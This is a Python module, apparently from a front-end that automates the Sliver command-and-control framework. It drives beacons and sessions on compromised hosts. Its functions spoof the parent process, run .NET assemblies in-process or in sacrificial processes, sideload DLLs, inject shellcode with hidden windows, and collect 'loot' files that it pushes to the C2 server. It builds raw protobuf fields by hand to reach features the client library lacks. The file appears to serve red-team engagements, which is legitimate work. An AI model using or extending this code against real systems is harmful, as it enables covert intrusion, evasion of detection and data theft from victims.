"""Base operation utilities shared by all operation modules."""

import asyncio
import gzip
import logging
from pathlib import Path

from ..core import sliver_client, task_manager
from ..core.async_bridge import submit_async
from ..core.database import get_db, execute_write, execute_write_returning, get_active_engagement_id
from ..core.config import LOOT_DIR

logger = logging.getLogger(__name__)

# Default beacon task timeout (seconds).  Beacons queue tasks and resolve
# them on next check-in, so this needs to be generous.
BEACON_TASK_TIMEOUT = 600

# Default sacrificial process settings
DEFAULT_PROCESS = r"C:\Windows\System32\WerFault.exe"
DEFAULT_PROCESS_ARGS = ["-u", "-p", "1234", "-s", "65536"]
DEFAULT_PPID_NAME = ""


def _set_request_id(req, interact):
    """Set the correct Request ID field for a session or beacon interact object.

    Sessions use Request.SessionID, beacons use Request.BeaconID.
    """
    if hasattr(interact, "_beacon") and interact._beacon is not None:
        req.Request.BeaconID = interact._beacon.ID
    else:
        req.Request.SessionID = interact._session.ID


def get_target_obj(interact):
    """Return the underlying protobuf object (session or beacon) from an interact.

    Useful for reading properties like Username, Hostname, Arch, etc.
    """
    if hasattr(interact, "_beacon") and interact._beacon is not None:
        return interact._beacon
    return interact._session


def _is_beacon(interact) -> bool:
    """Check if an interact object is a beacon (vs a session)."""
    return hasattr(interact, "_beacon") and interact._beacon is not None


async def _await_beacon_result(result, timeout: int = BEACON_TASK_TIMEOUT):
    """Await a beacon task future if needed.

    Beacon methods return asyncio.Future objects that resolve when the
    beacon checks in and the task result is available.  Session methods
    return the result directly.
    """
    if asyncio.isfuture(result):
        return await asyncio.wait_for(result, timeout=timeout)
    return result


class BaseOperation:
    """Mixin providing common operation utilities."""

    def __init__(self, op_id: str, session_id: str, target_type: str = "session", action_id: str = None):
        self.op_id = op_id
        self.session_id = session_id
        self.target_type = target_type
        self.action_id = action_id

    def log(self, message: str, level: str = "info"):
        task_manager.log_operation(self.op_id, message, level, action_id=self.action_id)

    def _format_cmd(self, cmd_type: str, exe: str, args: list = None, dest: str = None) -> str:
        """Return a console-style command string."""
        if cmd_type == "upload" and dest:
            return f"[*] {cmd_type} -- {exe} -> {dest}"
        elif args:
            parts = " ".join(str(a) for a in args)
            return f"[*] {cmd_type} -- {exe} {parts}"
        else:
            return f"[*] {cmd_type} -- {exe}"

    def log_cmd(self, cmd_type: str, exe: str, args: list = None, dest: str = None):
        """Log a Sliver command in console-style format to the info log."""
        self.log(self._format_cmd(cmd_type, exe, args, dest))

    def log_spoof(self, process: str, process_args: str, ppid_name: str, ppid: int):
        """Log the spoofed process configuration."""
        self.log(f"Running as spoofed process: {process} {process_args} (PPID: {ppid_name} -> {ppid or 'none'})")

    def log_output(self, body: str, cmd_type: str = None, exe: str = None,
                   args: list = None, dest: str = None, header: str = None):
        """Log command output to the Command Output panel.

        Includes a small gray header line showing which command produced it.
        Either pass cmd_type/exe/args to auto-format, or pass header directly.
        Messages prefixed with ``CMD:`` are split by the template into a
        header + body.
        """
        if header is None:
            header = self._format_cmd(cmd_type, exe, args, dest) if cmd_type else ""
        if header:
            msg = f"CMD:{header}\n{body}"
        else:
            msg = body
        self.log(msg, level="output")

    async def get_session(self):
        """Get interactive session or beacon depending on target_type."""
        return await self.get_interact()

    async def get_interact(self):
        """Get interactive session or beacon depending on target_type."""
        if self.target_type == "beacon":
            return await sliver_client.interact_beacon(self.session_id)
        return await sliver_client.interact_session(self.session_id)

    def _resolve_hostname(self) -> str:
        """Look up hostname for the current session/beacon ID.

        Uses the Sliver session cache (populated by dashboard polling) as the
        primary source, since the local DB sessions table may not have hostname.
        """
        hostname = sliver_client.get_hostname_for_session(self.session_id)
        if hostname:
            return hostname
        # Fallback to local DB
        try:
            db = get_db()
            for table in ("sessions", "beacons"):
                row = db.execute(
                    f"SELECT hostname FROM {table} WHERE id = ?", (self.session_id,)
                ).fetchone()
                if row and row["hostname"]:
                    return row["hostname"]
        except Exception:
            pass
        return ""

    def store_loot(
        self,
        loot_type: str,
        name: str,
        content: str = None,
        file_path: str = None,
        remote_path: str = None,
        description: str = None,
        size_bytes: int = None,
    ):
        hostname = self._resolve_hostname()
        engagement_id = get_active_engagement_id()
        local_loot_id = execute_write_returning(
            """INSERT INTO loot (operation_id, session_id, action_id, loot_type, name,
               description, file_path, content, remote_path, size_bytes, hostname, engagement_id, source)
               VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, 'local')""",
            (
                self.op_id,
                self.session_id,
                self.action_id,
                loot_type,
                name,
                description,
                file_path,
                content,
                remote_path,
                size_bytes,
                hostname,
                engagement_id,
            ),
        )

        # Push to Sliver server and record the server-assigned loot ID for dedup
        try:
            data = None
            if file_path and Path(file_path).exists():
                data = Path(file_path).read_bytes()
            elif content:
                data = content.encode("utf-8")
            if data:
                loot_name = f"{name} [{self.session_id[:8]}]"

                async def _push_and_record():
                    server_id = await sliver_client.server_loot_add(loot_name, data)
                    if server_id and local_loot_id:
                        execute_write(
                            "UPDATE loot SET server_loot_id = ? WHERE id = ?",
                            (server_id, local_loot_id),
                        )

                submit_async(_push_and_record())
        except Exception:
            pass  # Best-effort, don't fail the operation


def fmt_assembly(binary: str, arguments: str, ppid: int = 0, process: str = "",
                  process_args: list[str] = None, in_process: bool = False) -> str:
    """Format an execute-assembly command in Sliver CLI syntax."""
    parts = ["execute-assembly"]
    if in_process:
        parts.append("--in-process")
    else:
        if ppid:
            parts.append(f"-P {ppid}")
        if process:
            parts.append(f'-p "{process}"')
        if process_args:
            parts.append(f'-A "{" ".join(process_args)}"')
    parts.append("--")
    parts.append(binary)
    if arguments:
        parts.append(arguments)
    return " ".join(parts)


def fmt_sideload(dll: str, arguments: str = "", ppid: int = 0, process: str = "",
                 process_args: list[str] = None, entry_point: str = "") -> str:
    """Format a sideload command in Sliver CLI syntax."""
    parts = ["sideload"]
    if ppid:
        parts.append(f"-P {ppid}")
    if process:
        parts.append(f'-p "{process}"')
    if process_args:
        parts.append(f'-A "{" ".join(process_args)}"')
    if entry_point:
        parts.append(f"-e {entry_point}")
    parts.append("--")
    parts.append(dll)
    if arguments:
        parts.append(arguments)
    return " ".join(parts)


def fmt_execute(exe: str, arguments: str = "", ppid: int = 0) -> str:
    """Format an execute command in Sliver CLI syntax."""
    parts = ["execute"]
    if ppid:
        parts.append(f"-P {ppid}")
    parts.append(exe)
    if arguments:
        parts.append(f"-- {arguments}")
    return " ".join(parts)


def fmt_shellcode(filename: str, pid: int = 0) -> str:
    """Format an execute-shellcode command in Sliver CLI syntax."""
    parts = ["execute-shellcode", filename]
    if pid:
        parts.append(f"-p {pid}")
    return " ".join(parts)


async def resolve_ppid(session, ppid_value: str) -> int:
    """Resolve a PPID value to an integer PID.

    Accepts either a numeric PID string or a process name (e.g. "explorer.exe").
    If a name is given, uses ps() to find the first matching process.
    Returns 0 if resolution fails (Sliver treats 0 as "don't spoof").
    """
    if not ppid_value:
        return 0
    ppid_value = ppid_value.strip()
    # If it's already a number, use it directly
    try:
        return int(ppid_value)
    except ValueError:
        pass
    # It's a process name — resolve via ps()
    try:
        result = await session.ps()
        # For beacons, ps() returns a Future that resolves to a Ps protobuf
        if asyncio.isfuture(result):
            result = await asyncio.wait_for(result, timeout=BEACON_TASK_TIMEOUT)
        # result may be a Ps protobuf (with .Processes) or a list
        processes = getattr(result, "Processes", result) if not isinstance(result, list) else result
        for proc in processes:
            if hasattr(proc, "Executable") and proc.Executable.lower() == ppid_value.lower():
                return proc.Pid
    except Exception as e:
        logger.warning(f"ps() failed during PPID resolution: {e}")
    return 0


def parse_process_params(params: dict) -> dict:
    """Extract process spoofing parameters from action params.

    Returns a dict with:
        process: str — sacrificial process path
        process_args: list[str] — arguments for the sacrificial process
        ppid: str — parent PID (numeric or process name, resolved later)
    """
    process = params.get("process", "").strip() or DEFAULT_PROCESS
    ppid = params.get("ppid", "").strip() or DEFAULT_PPID_NAME

    raw_args = params.get("process_args", "").strip()
    if raw_args:
        process_args = raw_args.split()
    else:
        process_args = list(DEFAULT_PROCESS_ARGS)

    return {"process": process, "process_args": process_args, "ppid": ppid}


def parse_execute_params(params: dict) -> dict:
    """Extract execution parameters for the 'execute' method (ppid only).

    Uses the dedicated execute_ppid field if set, otherwise falls
    back to the general ppid field for backward compatibility.

    Returns a dict with:
        ppid: str — parent PID (numeric or process name, resolved later)
    """
    ppid = params.get("execute_ppid", "").strip()
    if not ppid:
        ppid = params.get("ppid", "").strip() or DEFAULT_PPID_NAME
    return {"ppid": ppid}


def parse_shellcode_params(params: dict) -> dict:
    """Extract shellcode injection parameters.

    Returns a dict with:
        shellcode_pid: str — target process name or PID for injection.
                             Empty string means pid 0 (inject into self).
    """
    return {"shellcode_pid": params.get("shellcode_pid", "").strip()}


async def resolve_shellcode_pid(session, pid_value: str) -> int:
    """Resolve a shellcode injection target to an integer PID.

    Accepts either a numeric PID string or a process name (e.g. "notepad.exe").
    If a name is given, uses ps() to find the first matching process.
    Returns 0 if empty or resolution fails (pid 0 = inject into current process).
    """
    if not pid_value:
        return 0
    pid_value = pid_value.strip()
    if not pid_value:
        return 0
    try:
        return int(pid_value)
    except ValueError:
        pass
    try:
        result = await session.ps()
        # For beacons, ps() returns a Future that resolves to a Ps protobuf
        if asyncio.isfuture(result):
            result = await asyncio.wait_for(result, timeout=BEACON_TASK_TIMEOUT)
        # result may be a Ps protobuf (with .Processes) or a list
        processes = getattr(result, "Processes", result) if not isinstance(result, list) else result
        for proc in processes:
            if hasattr(proc, "Executable") and proc.Executable.lower() == pid_value.lower():
                return proc.Pid
    except Exception as e:
        logger.warning(f"ps() failed during shellcode PID resolution: {e}")
    return 0


async def upload_overwrite(session, remote_path: str, data: bytes, timeout: int = 300):
    """Upload a file to the target with Overwrite=true.

    For beacons, falls back to sliver-py's upload() which handles the beacon
    task lifecycle (queueing + future resolution on check-in).

    For sessions, builds a raw protobuf request with Overwrite=true appended,
    since sliver-py 0.0.19's UploadReq doesn't include that field.
    """
    if _is_beacon(session):
        result = await session.upload(remote_path, data)
        return await _await_beacon_result(result, timeout=timeout)

    from sliver.pb.sliverpb import sliver_pb2

    req = sliver_pb2.UploadReq(Path=remote_path, Data=data, IsIOC=False)
    _set_request_id(req, session)
    req.Request.Timeout = int(timeout * 1_000_000_000)

    # Append Overwrite=true (field 7, wire type 0/varint, value 1)
    # Tag byte: (7 << 3) | 0 = 0x38, value: 0x01
    raw_request = req.SerializeToString() + b"\x38\x01"

    call = session._channel.unary_unary(
        "/rpcpb.SliverRPC/Upload",
        request_serializer=lambda x: x,
        response_deserializer=sliver_pb2.Upload.FromString,
    )
    return await call(raw_request, timeout=timeout)


async def execute_long(
    session, exe: str, args: list[str] = None, output: bool = True,
    timeout: int = 300, ppid: int = 0, hidden: bool = True,
):
    """Execute a command with a custom timeout, optional PPID spoofing, and hidden window.

    For beacons, falls back to sliver-py's execute() which handles the beacon
    task lifecycle.  PPid spoofing and hidden window are not available for beacons.

    For Windows sessions, uses the ExecuteWindows RPC which supports HideWindow.
    For non-Windows sessions, uses the standard Execute RPC (hidden is ignored).
    """
    if _is_beacon(session):
        if ppid:
            logger.debug("PPid spoofing not supported for beacons, ignoring ppid=%d", ppid)
        result = await session.execute(exe, args or [], output)
        return await _await_beacon_result(result, timeout=timeout)

    from sliver.pb.sliverpb import sliver_pb2

    target_os = getattr(get_target_obj(session), "OS", "").lower()

    if target_os == "windows":
        # Use ExecuteWindows RPC for HideWindow support
        req = sliver_pb2.ExecuteWindowsReq(
            Path=exe, Args=args or [], Output=output,
        )
        if ppid:
            req.PPid = ppid
        _set_request_id(req, session)
        req.Request.Timeout = int(timeout * 1_000_000_000)

        # sliver-py 0.0.19 doesn't expose HideWindow (field 7) on ExecuteWindowsReq.
        # Append it as raw protobuf: tag (7 << 3)|0 = 0x38, value 0x01.
        base_bytes = req.SerializeToString()
        extra = b"\x38\x01" if hidden else b""
        raw_request = base_bytes + extra

        call = session._channel.unary_unary(
            "/rpcpb.SliverRPC/ExecuteWindows",
            request_serializer=lambda x: x,
            response_deserializer=sliver_pb2.Execute.FromString,
        )
        return await call(raw_request, timeout=timeout)

    # Non-Windows: standard Execute RPC (no HideWindow support)
    req = sliver_pb2.ExecuteReq(Path=exe, Args=args or [], Output=output)
    if ppid:
        req.PPid = ppid
    _set_request_id(req, session)
    req.Request.Timeout = int(timeout * 1_000_000_000)
    return await session._stub.Execute(req, timeout=timeout)


def _encode_varint(value: int) -> bytes:
    """Encode an integer as a protobuf varint."""
    result = b""
    while value > 0x7F:
        result += bytes([0x80 | (value & 0x7F)])
        value >>= 7
    result += bytes([value])
    return result


async def execute_assembly_inprocess(
    session,
    assembly: bytes,
    arguments: str | list[str] = "",
    timeout: int = 600,
    process: str = "",
    ppid: int = 0,
    process_args: list[str] = None,
):
    """Execute a .NET assembly in-process with a long timeout.

    For beacons, falls back to sliver-py's execute_assembly() which handles
    the beacon task lifecycle.  InProcess, PPid, ProcessArgs, and per-call
    timeout are not available for beacons — the assembly runs in the
    standard sacrificial process mode instead.

    For sessions, builds the protobuf request manually to support InProcess,
    PPid, ProcessArgs, repeated string arguments, and custom timeout.
    """
    # Normalize arguments to a single string for the sliver-py fallback
    if isinstance(arguments, list):
        arg_str = " ".join(arguments)
    else:
        arg_str = arguments or ""

    if _is_beacon(session):
        if ppid:
            logger.debug("PPid spoofing not supported for beacons, ignoring")
        result = await session.execute_assembly(
            assembly, arg_str, process or DEFAULT_PROCESS,
            False, "x84", "", "", "",
        )
        return await _await_beacon_result(result, timeout=timeout)

    from sliver.pb.sliverpb import sliver_pb2

    req = sliver_pb2.ExecuteAssemblyReq()
    req.Assembly = assembly
    # Don't set req.Arguments — we'll encode it as repeated below
    req.Process = process or DEFAULT_PROCESS
    req.IsDLL = False
    req.Arch = "x84"
    req.ClassName = ""
    req.Method = ""
    req.AppDomain = ""
    req.InProcess = True
    if ppid:
        req.PPid = ppid
    _set_request_id(req, session)
    req.Request.Timeout = int(timeout * 1_000_000_000)

    # Build argument list: accept str (split on whitespace) or list[str]
    if isinstance(arguments, list):
        arg_list = arguments
    else:
        arg_list = arguments.split() if arguments else []

    # Serialize base request, then append Arguments as repeated string
    # field 2 entries (tag 0x12 = field 2, wire type 2)
    base_bytes = req.SerializeToString()
    args_bytes = b""
    for arg in arg_list:
        encoded = arg.encode("utf-8")
        args_bytes += b"\x12" + _encode_varint(len(encoded)) + encoded

    # Append ProcessArgs as repeated string field 11 entries
    # Tag: (11 << 3) | 2 = 0x5a, wire type 2 (length-delimited)
    pa_bytes = b""
    for pa in (process_args or []):
        encoded = pa.encode("utf-8")
        pa_bytes += b"\x5a" + _encode_varint(len(encoded)) + encoded

    raw_request = base_bytes + args_bytes + pa_bytes

    # Call gRPC directly with raw bytes to bypass sliver-py's scalar
    # serializer which would discard the repeated string encoding
    call = session._channel.unary_unary(
        "/rpcpb.SliverRPC/ExecuteAssembly",
        request_serializer=lambda x: x,
        response_deserializer=sliver_pb2.ExecuteAssembly.FromString,
    )
    return await call(raw_request, timeout=timeout)


async def execute_assembly_sacrificial(
    session,
    assembly: bytes,
    arguments: str = "",
    timeout: int = 600,
    process: str = "",
    ppid: int = 0,
    process_args: list[str] = None,
):
    """Execute a .NET assembly in a sacrificial process with a long timeout.

    For beacons, falls back to sliver-py's execute_assembly() which handles
    the beacon task lifecycle.  PPid, ProcessArgs, and per-call timeout are
    not available for beacons.

    For sessions, builds the protobuf request manually to support PPid,
    ProcessArgs, and custom timeout.
    """
    if _is_beacon(session):
        if ppid:
            logger.debug("PPid spoofing not supported for beacons, ignoring")
        result = await session.execute_assembly(
            assembly, arguments, process or DEFAULT_PROCESS,
            False, "x84", "", "", "",
        )
        return await _await_beacon_result(result, timeout=timeout)

    from sliver.pb.sliverpb import sliver_pb2

    req = sliver_pb2.ExecuteAssemblyReq()
    req.Assembly = assembly
    req.Arguments = arguments  # scalar string — Donut joins anyway
    req.Process = process or DEFAULT_PROCESS
    req.IsDLL = False
    req.Arch = "x84"
    req.ClassName = ""
    req.Method = ""
    req.AppDomain = ""
    req.InProcess = False
    if ppid:
        req.PPid = ppid
    _set_request_id(req, session)
    req.Request.Timeout = int(timeout * 1_000_000_000)

    # Append ProcessArgs as repeated string field 11 entries
    # since sliver-py 0.0.19 doesn't expose this field natively.
    # Tag: (11 << 3) | 2 = 0x5a, wire type 2 (length-delimited)
    base_bytes = req.SerializeToString()
    pa_bytes = b""
    for pa in (process_args or []):
        encoded = pa.encode("utf-8")
        pa_bytes += b"\x5a" + _encode_varint(len(encoded)) + encoded

    if pa_bytes:
        raw_request = base_bytes + pa_bytes
        call = session._channel.unary_unary(
            "/rpcpb.SliverRPC/ExecuteAssembly",
            request_serializer=lambda x: x,
            response_deserializer=sliver_pb2.ExecuteAssembly.FromString,
        )
        return await call(raw_request, timeout=timeout)

    call = session._channel.unary_unary(
        "/rpcpb.SliverRPC/ExecuteAssembly",
        request_serializer=sliver_pb2.ExecuteAssemblyReq.SerializeToString,
        response_deserializer=sliver_pb2.ExecuteAssembly.FromString,
    )
    return await call(req, timeout=timeout)


async def sideload_with_params(
    session,
    data: bytes,
    process_name: str = "",
    arguments: str = "",
    entry_point: str = "",
    kill: bool = False,
    ppid: int = 0,
    process_args: list[str] = None,
    timeout: int = 60,
):
    """Sideload a shared library with PPid and ProcessArgs support.

    For beacons, falls back to sliver-py's sideload() which handles the
    beacon task lifecycle.  PPid and ProcessArgs are not available for beacons.

    For sessions, builds the SideloadReq manually and appends PPid/ProcessArgs
    as raw protobuf bytes.
    """
    if _is_beacon(session):
        if ppid:
            logger.debug("PPid spoofing not supported for beacons, ignoring")
        result = await session.sideload(
            data, process_name or DEFAULT_PROCESS, arguments, entry_point, kill,
        )
        return await _await_beacon_result(result, timeout=timeout)

    from sliver.pb.sliverpb import sliver_pb2

    req = sliver_pb2.SideloadReq(
        Data=data,
        ProcessName=process_name or DEFAULT_PROCESS,
        Args=arguments,
        EntryPoint=entry_point,
        Kill=kill,
    )
    _set_request_id(req, session)
    req.Request.Timeout = int(timeout * 1_000_000_000)

    base_bytes = req.SerializeToString()
    extra = b""

    # Append PPid (field 10, wire type 0/varint)
    # Tag: (10 << 3) | 0 = 0x50
    if ppid:
        extra += b"\x50" + _encode_varint(ppid)

    # Append ProcessArgs as repeated string (field 11, wire type 2)
    # Tag: (11 << 3) | 2 = 0x5a
    for pa in (process_args or []):
        encoded = pa.encode("utf-8")
        extra += b"\x5a" + _encode_varint(len(encoded)) + encoded

    raw_request = base_bytes + extra

    call = session._channel.unary_unary(
        "/rpcpb.SliverRPC/Sideload",
        request_serializer=lambda x: x,
        response_deserializer=sliver_pb2.Sideload.FromString,
    )
    return await call(raw_request, timeout=timeout)


def extract_download_data(dl) -> bytes:
    """Extract raw file bytes from a Sliver Download protobuf.

    Sliver compresses download data with gzip by default.
    The Encoder field indicates the compression method.
    """
    data = dl.Data
    if not data:
        return b""
    if getattr(dl, "Encoder", "") == "gzip":
        try:
            data = gzip.decompress(data)
        except (gzip.BadGzipFile, OSError):
            pass  # Not actually gzip, use raw data
    return data


def _normalize_text_encoding(data: bytes) -> bytes:
    """Detect UTF-16/BOM encoded text and convert to UTF-8.

    Windows files (e.g. PowerShell history) are often UTF-16LE with BOM,
    which renders as garbage if read as UTF-8.
    """
    # UTF-16 BOM (LE or BE) — use 'utf-16' which auto-detects and strips BOM
    if data[:2] in (b"\xff\xfe", b"\xfe\xff"):
        try:
            return data.decode("utf-16").encode("utf-8")
        except (UnicodeDecodeError, UnicodeEncodeError):
            pass
    # UTF-8 BOM
    if data[:3] == b"\xef\xbb\xbf":
        return data[3:]
    # Heuristic: lots of null bytes interspersed usually means UTF-16 without BOM
    if len(data) > 4 and (data[1::2] == b"\x00" * (len(data) // 2)):
        try:
            return data.decode("utf-16-le").encode("utf-8")
        except (UnicodeDecodeError, UnicodeEncodeError):
            pass
    return data


_TEXT_EXTENSIONS = {".txt", ".ps1", ".log", ".csv", ".xml", ".json", ".ini", ".cfg", ".conf"}


def save_loot_file(op_id: str, session_id: str, filename: str, data: bytes) -> str:
    """Save loot file to local filesystem, return path."""
    loot_dir = LOOT_DIR / session_id[:8] / op_id[:8]
    loot_dir.mkdir(parents=True, exist_ok=True)

    safe_name = "".join(c if c.isalnum() or c in ".-_" else "_" for c in filename)
    file_path = loot_dir / safe_name

    # Normalize encoding for text files so they render properly
    ext = Path(filename).suffix.lower()
    if ext in _TEXT_EXTENSIONS:
        data = _normalize_text_encoding(data)

    with open(file_path, "wb") as f:
        f.write(data)

    return str(file_path)


def generate_peas_report(raw_output: str, output_dir: str, loot_id: int) -> str | None:
    """Run ParsingPeas on raw WinPEAS/LinPEAS output.

    Generates an HTML report + companion JSON in *output_dir*.
    Patches the HTML so the JSON fetch uses an absolute URL that works
    when the report is served via iframe.

    Returns the HTML report file path, or None on failure.
    """
    try:
        from .peas_parser import PeasParser, ReportGenerator
    except Exception as e:
        logger.warning(f"ParsingPeas parser not available: {e}")
        return None

    try:
        parser = PeasParser(raw_output)
        parser.parse()

        generator = ReportGenerator(parser, output_dir)
        report_name = generator.generate()
        report_path = Path(output_dir) / report_name

        # The HTML template references the JSON via a relative filename e.g.
        #   const TERMINAL_FILE = 'terminal_host_20260301.json';
        # Inside an iframe served at /results/report/<id>, the browser resolves
        # relative fetches against that URL path.  Patch it to use the
        # report-asset endpoint so the JSON loads correctly.
        json_name = f"terminal_{parser.hostname}_{generator.timestamp}.json"
        html_content = report_path.read_text(encoding="utf-8")
        html_content = html_content.replace(
            f"'{json_name}'",
            f"'/results/report-asset/{loot_id}/{json_name}'",
        )
        report_path.write_text(html_content, encoding="utf-8")

        logger.info(f"ParsingPeas report generated: {report_path}")
        return str(report_path)
    except Exception as e:
        logger.warning(f"Failed to generate ParsingPeas report: {e}")
        return None
